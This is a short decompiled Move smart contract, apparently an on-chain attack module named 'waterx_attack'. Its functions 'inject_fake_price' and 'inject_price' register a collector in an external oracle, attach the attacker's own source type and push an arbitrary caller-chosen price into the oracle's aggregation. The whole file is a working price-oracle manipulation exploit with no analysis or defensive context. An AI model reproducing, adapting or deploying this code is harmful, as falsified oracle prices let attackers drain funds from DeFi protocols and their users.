module 0xc41ef905f91a5937e352537b6e9a52e22bac5dbb0110310a6a2a9a54eb637c3e::waterx_attack {
    struct OurSource has drop {
        dummy_field: bool,
    }

    public entry fun inject_fake_price(arg0: &mut 0xd6fd5fa8be2f2cb3042fbb11f31f26c27280676f6a08681b16cbb5e4cb64f24e::oracle::Oracle, arg1: 0x1::string::String) {
        0xd6fd5fa8be2f2cb3042fbb11f31f26c27280676f6a08681b16cbb5e4cb64f24e::oracle::register_price_at_timestamp(arg0, 0xd6fd5fa8be2f2cb3042fbb11f31f26c27280676f6a08681b16cbb5e4cb64f24e::oracle::new_collector(arg1));
    }

    public entry fun inject_price(arg0: &mut 0xd6fd5fa8be2f2cb3042fbb11f31f26c27280676f6a08681b16cbb5e4cb64f24e::oracle::Oracle, arg1: 0x1::string::String, arg2: &0x2::clock::Clock, arg3: u128) {
        let v0 = 0xd6fd5fa8be2f2cb3042fbb11f31f26c27280676f6a08681b16cbb5e4cb64f24e::oracle::new_collector(arg1);
        let v1 = OurSource{dummy_field: false};
        0xd6fd5fa8be2f2cb3042fbb11f31f26c27280676f6a08681b16cbb5e4cb64f24e::collector::collect<OurSource>(&mut v0, v1, 0x1::option::some<0x665188033384920a5bb5dcfb2ef21f54b4568d08b431718b97e02e5c184b92cc::float::Float>(0x665188033384920a5bb5dcfb2ef21f54b4568d08b431718b97e02e5c184b92cc::float::from_scaled_val(arg3)));
        0xd6fd5fa8be2f2cb3042fbb11f31f26c27280676f6a08681b16cbb5e4cb64f24e::oracle::aggregate(arg0, v0, arg2);
    }

    // decompiled from Move bytecode v7
}

